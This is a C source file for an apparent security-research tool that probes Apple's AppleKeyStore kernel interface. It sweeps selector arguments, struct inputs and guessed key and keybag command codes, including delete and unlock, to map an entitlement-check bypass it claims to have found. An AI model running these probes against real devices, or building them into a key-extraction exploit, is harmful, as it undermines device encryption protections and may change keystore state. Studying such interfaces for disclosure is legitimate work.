/*
 * aks_confused_deputy.c -- AppleKeyStore selectors 8 & 32 confused deputy analysis
 *
 * These selectors show a critical pattern:
 *   - No args: NotPermitted (entitlement check)
 *   - 2+ scalars (zeros): BadArg (past entitlement check)
 *   - s[0]=1: 0xe00002f0 / NotReadable (real SEP work, ~50us)
 *
 * This means the entitlement check only applies to the no-args path.
 * With correct arguments, we bypass the entitlement gate entirely.
 *
 * This tool exhaustively probes sel 8 and 32 to:
 *   1. Map all argument combinations that bypass the gate
 *   2. Find argument values that produce SUCCESS
 *   3. Analyze timing for SEP interaction depth
 *   4. Test struct inputs for deeper dispatch
 *
 * MacBook Neo (Mac17,5) — Apple A18 Pro (t8140), macOS 26 Tahoe
 * Authorized security research tool.
 *
 * Compile: clang -o aks_confused_deputy aks_confused_deputy.c -framework IOKit -framework CoreFoundation -O2
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>
#include <stdint.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <IOKit/IOReturn.h>
#include <CoreFoundation/CoreFoundation.h>

#define TIMING_ROUNDS 10

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case kIOReturnSuccess:         return "SUCCESS";
        case kIOReturnBadArgument:     return "BadArg";
        case kIOReturnNotPermitted:    return "NotPermitted";
        case kIOReturnUnsupported:     return "Unsupported";
        case kIOReturnNotPrivileged:   return "NotPrivileged";
        case kIOReturnNotReadable:     return "NotReadable";
        case kIOReturnNoMemory:        return "NoMemory";
        case kIOReturnNotOpen:         return "NotOpen";
        case kIOReturnError:           return "Error";
        case kIOReturnExclusiveAccess: return "Exclusive";
        case kIOReturnInternalError:   return "InternalErr";
        case kIOReturnAborted:         return "Aborted";
        default:                       return NULL;
    }
}

static void print_kr(kern_return_t kr) {
    const char *name = kr_name(kr);
    if (name) printf("%s", name);
    else printf("0x%08x", kr);
}

static uint64_t time_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000 + tv.tv_usec;
}

static io_connect_t open_keystore(void) {
    io_service_t service;
    io_connect_t conn = 0;
    io_iterator_t iter;
    kern_return_t kr;

    CFMutableDictionaryRef match = IOServiceMatching("AppleKeyStore");
    if (!match) { fprintf(stderr, "IOServiceMatching failed\n"); return 0; }

    kr = IOServiceGetMatchingServices(kIOMainPortDefault, match, &iter);
    if (kr != KERN_SUCCESS) {
        fprintf(stderr, "IOServiceGetMatchingServices: 0x%08x\n", kr);
        return 0;
    }

    service = IOIteratorNext(iter);
    IOObjectRelease(iter);
    if (!service) { fprintf(stderr, "No AppleKeyStore service found\n"); return 0; }

    kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) {
        fprintf(stderr, "IOServiceOpen failed: 0x%08x\n", kr);
        return 0;
    }

    return conn;
}

static void probe_selector_detailed(io_connect_t conn, uint32_t sel) {
    printf("\n========================================\n");
    printf("  Selector %u — Confused Deputy Analysis\n", sel);
    printf("========================================\n\n");

    /* Phase A: Scalar count sweep with timing */
    printf("--- Phase A: Scalar count sweep (0-8) ---\n");
    printf("%-6s %-16s %8s %8s  Notes\n", "Count", "Result", "Avg(us)", "Jitter");

    for (uint32_t cnt = 0; cnt <= 8; cnt++) {
        uint64_t scalars[8] = {0};
        uint64_t total = 0, min_t = UINT64_MAX, max_t = 0;
        kern_return_t kr = 0;

        for (int r = 0; r < TIMING_ROUNDS; r++) {
            uint64_t t0 = time_us();
            kr = IOConnectCallScalarMethod(conn, sel, scalars, cnt, NULL, NULL);
            uint64_t t1 = time_us();
            uint64_t d = t1 - t0;
            total += d;
            if (d < min_t) min_t = d;
            if (d > max_t) max_t = d;
        }

        uint64_t avg = total / TIMING_ROUNDS;
        printf("%-6u ", cnt);
        print_kr(kr);
        const char *name = kr_name(kr);
        int len = name ? (int)strlen(name) : 10;
        for (int p = len; p < 16; p++) printf(" ");
        printf("%8llu %8llu", avg, max_t - min_t);

        if (kr == kIOReturnNotPermitted) printf("  [ENTITLEMENT GATE]");
        else if (kr == (kern_return_t)0xe00002f0) printf("  [BYPASSED → SEP]");
        else if (kr == kIOReturnSuccess) printf("  ** SUCCESS — GATE BYPASSED **");
        else if (kr == kIOReturnBadArgument) printf("  [past gate, wrong args]");
        printf("\n");
    }

    /* Phase B: s[0] value sweep — what values bypass the gate? */
    printf("\n--- Phase B: s[0] value sweep (2 scalars, varying s[0]) ---\n");
    printf("%-20s %-16s %8s  Notes\n", "s[0]", "Result", "Avg(us)");

    uint64_t test_values[] = {
        0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 15, 16, 31, 32, 50, 64, 100,
        127, 128, 255, 256, 511, 512, 1023, 1024, 0xFFFF, 0x10000,
        0xFFFFFFFF, 0x100000000ULL, 0xFFFFFFFFFFFFFFFFULL
    };

    for (size_t vi = 0; vi < sizeof(test_values)/sizeof(test_values[0]); vi++) {
        uint64_t scalars[2] = {test_values[vi], 0};
        uint64_t total = 0;
        kern_return_t kr = 0;

        for (int r = 0; r < TIMING_ROUNDS; r++) {
            uint64_t t0 = time_us();
            kr = IOConnectCallScalarMethod(conn, sel, scalars, 2, NULL, NULL);
            uint64_t t1 = time_us();
            total += (t1 - t0);
        }

        uint64_t avg = total / TIMING_ROUNDS;
        char label[32];
        if (test_values[vi] <= 0xFFFF)
            snprintf(label, sizeof(label), "0x%llx (%llu)", test_values[vi], test_values[vi]);
        else
            snprintf(label, sizeof(label), "0x%llx", test_values[vi]);

        printf("%-20s ", label);
        print_kr(kr);
        const char *name = kr_name(kr);
        int len = name ? (int)strlen(name) : 10;
        for (int p = len; p < 16; p++) printf(" ");
        printf("%8llu", avg);

        if (kr == (kern_return_t)0xe00002f0) printf("  [SEP interaction]");
        else if (kr == kIOReturnSuccess) printf("  ** SUCCESS **");
        else if (kr != kIOReturnBadArgument) {
            printf("  [INTERESTING: ");
            print_kr(kr);
            printf("]");
        }
        printf("\n");
    }

    /* Phase C: s[1] value sweep (with s[0]=1 to bypass gate) */
    printf("\n--- Phase C: s[1] value sweep (s[0]=1, varying s[1]) ---\n");
    printf("%-20s %-16s %8s\n", "s[1]", "Result", "Avg(us)");

    for (size_t vi = 0; vi < sizeof(test_values)/sizeof(test_values[0]); vi++) {
        uint64_t scalars[2] = {1, test_values[vi]};
        uint64_t total = 0;
        kern_return_t kr = 0;

        for (int r = 0; r < TIMING_ROUNDS; r++) {
            uint64_t t0 = time_us();
            kr = IOConnectCallScalarMethod(conn, sel, scalars, 2, NULL, NULL);
            uint64_t t1 = time_us();
            total += (t1 - t0);
        }

        uint64_t avg = total / TIMING_ROUNDS;
        char label[32];
        if (test_values[vi] <= 0xFFFF)
            snprintf(label, sizeof(label), "0x%llx (%llu)", test_values[vi], test_values[vi]);
        else
            snprintf(label, sizeof(label), "0x%llx", test_values[vi]);

        printf("%-20s ", label);
        print_kr(kr);
        const char *name = kr_name(kr);
        int len = name ? (int)strlen(name) : 10;
        for (int p = len; p < 16; p++) printf(" ");
        printf("%8llu", avg);

        if (kr != (kern_return_t)0xe00002f0 && kr != kIOReturnBadArgument) {
            printf("  ** DIFFERENT **");
        }
        printf("\n");
    }

    /* Phase D: 3+ scalars with s[0]=1 */
    printf("\n--- Phase D: Additional scalars (s[0]=1) ---\n");
    for (uint32_t cnt = 3; cnt <= 8; cnt++) {
        uint64_t scalars[8] = {1, 0, 0, 0, 0, 0, 0, 0};
        uint64_t t0 = time_us();
        kern_return_t kr = IOConnectCallScalarMethod(conn, sel, scalars, cnt, NULL, NULL);
        uint64_t t1 = time_us();
        printf("  %u scalars (s[0]=1): ", cnt);
        print_kr(kr);
        printf(" (%llu us)\n", t1 - t0);
    }

    /* Phase E: Output capture with gate-bypassing args */
    printf("\n--- Phase E: Output capture (s[0]=1, s[1]=0) ---\n");

    /* Scalar output */
    uint64_t scalar_out[16];
    uint32_t scalar_out_cnt = 16;
    memset(scalar_out, 0xAA, sizeof(scalar_out));
    uint64_t scalars_in[2] = {1, 0};
    kern_return_t kr = IOConnectCallScalarMethod(conn, sel, scalars_in, 2,
                                                  scalar_out, &scalar_out_cnt);
    printf("  scalar_out: ");
    print_kr(kr);
    printf(", count=%u", scalar_out_cnt);
    if (scalar_out_cnt > 0 && kr == kIOReturnSuccess) {
        printf(" ->");
        for (uint32_t j = 0; j < scalar_out_cnt && j < 8; j++)
            printf(" [%u]=0x%llx", j, scalar_out[j]);
    }
    printf("\n");

    /* Struct output */
    uint8_t struct_out[4096];
    size_t struct_out_size = sizeof(struct_out);
    memset(struct_out, 0xBB, sizeof(struct_out));
    kr = IOConnectCallMethod(conn, sel,
        scalars_in, 2, NULL, 0,
        scalar_out, &scalar_out_cnt,
        struct_out, &struct_out_size);
    printf("  combined: ");
    print_kr(kr);
    printf(", scalar_out=%u, struct_out=%zu\n", scalar_out_cnt, struct_out_size);

    /* Phase F: Struct input with gate-bypassing scalars */
    printf("\n--- Phase F: Struct input + scalar bypass (s[0]=1) ---\n");
    static const size_t struct_sizes[] = {8, 16, 20, 32, 64, 128, 132, 256, 512, 1024, 2048, 4096};
    uint8_t struct_in[4096];

    for (size_t si = 0; si < sizeof(struct_sizes)/sizeof(struct_sizes[0]); si++) {
        size_t sz = struct_sizes[si];

        /* Try all zeros */
        memset(struct_in, 0, sizeof(struct_in));
        kr = IOConnectCallMethod(conn, sel,
            scalars_in, 2, struct_in, sz,
            NULL, NULL, NULL, NULL);
        printf("  struct(%4zu) zeros: ", sz);
        print_kr(kr);

        /* Try pattern (key-like data) */
        memset(struct_in, 0x41, sizeof(struct_in));
        kern_return_t kr2 = IOConnectCallMethod(conn, sel,
            scalars_in, 2, struct_in, sz,
            NULL, NULL, NULL, NULL);
        printf("  pattern: ");
        print_kr(kr2);

        if (kr != kr2) printf("  ** INPUT SENSITIVE **");
        printf("\n");
    }

    /* Phase G: Known AKS command codes in s[0] */
    printf("\n--- Phase G: AKS command code probing (historical selectors map) ---\n");
    printf("  AKS operations use command codes. Testing known values...\n");

    /* From XNU aks_operations: key create=0, key delete=1, key query=2, etc. */
    struct { uint64_t code; const char *desc; } aks_ops[] = {
        {0, "AKS_KEY_CREATE"}, {1, "AKS_KEY_DELETE"}, {2, "AKS_KEY_QUERY"},
        {3, "AKS_KEY_WRAP"}, {4, "AKS_KEY_UNWRAP"}, {5, "AKS_KEYBAG_CREATE"},
        {6, "AKS_KEYBAG_LOCK"}, {7, "AKS_KEYBAG_UNLOCK"}, {8, "AKS_KEYBAG_DELETE"},
        {9, "AKS_KEYBAG_GET_STATE"}, {10, "AKS_KEYBAG_CHANGE_SECRET"},
        {0x10, "maybe_sel_16"}, {0x20, "maybe_sel_32"},
        {0x100, "extended_op_256"}, {0x200, "extended_op_512"},
    };

    for (size_t i = 0; i < sizeof(aks_ops)/sizeof(aks_ops[0]); i++) {
        uint64_t s[2] = {aks_ops[i].code, 0};
        uint64_t t0 = time_us();
        kr = IOConnectCallScalarMethod(conn, sel, s, 2, NULL, NULL);
        uint64_t t1 = time_us();
        printf("  %-25s s[0]=%3llu: ", aks_ops[i].desc, aks_ops[i].code);
        print_kr(kr);
        printf(" (%llu us)", t1 - t0);
        if (kr == (kern_return_t)0xe00002f0) printf(" [SEP]");
        else if (kr == kIOReturnSuccess) printf(" ** SUCCESS **");
        printf("\n");
    }
}

int main(int argc, char **argv) {
    (void)argc; (void)argv;

    setlinebuf(stdout);
    setlinebuf(stderr);

    printf("================================================================\n");
    printf("  AppleKeyStore Confused Deputy Analysis — Neo (A18 Pro)\n");
    printf("  Target: MacBook Neo (Mac17,5), t8140, macOS 26 Tahoe\n");
    printf("  Selectors: 8, 32 (entitlement-gated, bypassable)\n");
    printf("================================================================\n");

    io_connect_t conn = open_keystore();
    if (!conn) {
        fprintf(stderr, "FATAL: Cannot open AppleKeyStore UserClient\n");
        return 1;
    }
    printf("AppleKeyStore UserClient opened (conn=0x%x)\n", conn);

    /* Also probe sel 17, 31, 35 which show NotReadable behavior */
    probe_selector_detailed(conn, 8);
    probe_selector_detailed(conn, 32);

    /* Brief probe of sel 17 and 35 (0xe00002f0 with real work) */
    printf("\n========================================\n");
    printf("  Selectors 17 & 35 — SEP interaction analysis\n");
    printf("========================================\n\n");

    for (uint32_t sel_test = 17; sel_test <= 35; sel_test += 18) {
        printf("--- Selector %u ---\n", sel_test);

        /* Scalar sweep */
        for (uint32_t cnt = 0; cnt <= 4; cnt++) {
            uint64_t s[4] = {0};
            uint64_t total = 0;
            kern_return_t kr = 0;
            for (int r = 0; r < 5; r++) {
                uint64_t t0 = time_us();
                kr = IOConnectCallScalarMethod(conn, sel_test, s, cnt, NULL, NULL);
                uint64_t t1 = time_us();
                total += (t1 - t0);
            }
            printf("  scalar(%u): ", cnt);
            print_kr(kr);
            printf(" (%llu us avg)\n", total / 5);
        }

        /* With s[0]=1 */
        uint64_t s1[2] = {1, 0};
        uint64_t t0 = time_us();
        kern_return_t kr = IOConnectCallScalarMethod(conn, sel_test, s1, 2, NULL, NULL);
        uint64_t t1 = time_us();
        printf("  s[0]=1: ");
        print_kr(kr);
        printf(" (%llu us)\n", t1 - t0);

        /* Struct input */
        uint8_t sbuf[132];
        memset(sbuf, 0, sizeof(sbuf));
        kr = IOConnectCallStructMethod(conn, sel_test, sbuf, 132, NULL, NULL);
        printf("  struct(132): ");
        print_kr(kr);
        printf("\n");

        /* Output capture */
        uint64_t sout[16];
        uint32_t sout_cnt = 16;
        kr = IOConnectCallScalarMethod(conn, sel_test, NULL, 0, sout, &sout_cnt);
        printf("  output: ");
        print_kr(kr);
        printf(" count=%u\n", sout_cnt);
        if (sout_cnt > 0 && kr == kIOReturnSuccess) {
            for (uint32_t j = 0; j < sout_cnt && j < 4; j++)
                printf("    [%u] = 0x%llx\n", j, sout[j]);
        }
        printf("\n");
    }

    /* Also probe sel 31 which transitions BadArg -> 0xe00002f0 with 1 arg */
    printf("--- Selector 31 (BadArg -> NotReadable with 1 arg) ---\n");
    for (uint32_t cnt = 0; cnt <= 4; cnt++) {
        uint64_t s[4] = {0};
        kern_return_t kr = IOConnectCallScalarMethod(conn, 31, s, cnt, NULL, NULL);
        printf("  scalar(%u): ", cnt);
        print_kr(kr);
        printf("\n");
    }
    /* s[0] sweep for 31 */
    printf("  s[0] values:\n");
    uint64_t vals[] = {0, 1, 2, 3, 10, 100, 0xFF, 0xFFFF};
    for (size_t i = 0; i < sizeof(vals)/sizeof(vals[0]); i++) {
        uint64_t s[1] = {vals[i]};
        uint64_t t0 = time_us();
        kern_return_t kr = IOConnectCallScalarMethod(conn, 31, s, 1, NULL, NULL);
        uint64_t t1 = time_us();
        printf("    s[0]=%llu: ", vals[i]);
        print_kr(kr);
        printf(" (%llu us)\n", t1 - t0);
    }

    IOServiceClose(conn);
    printf("\nAnalysis complete.\n");
    return 0;
}
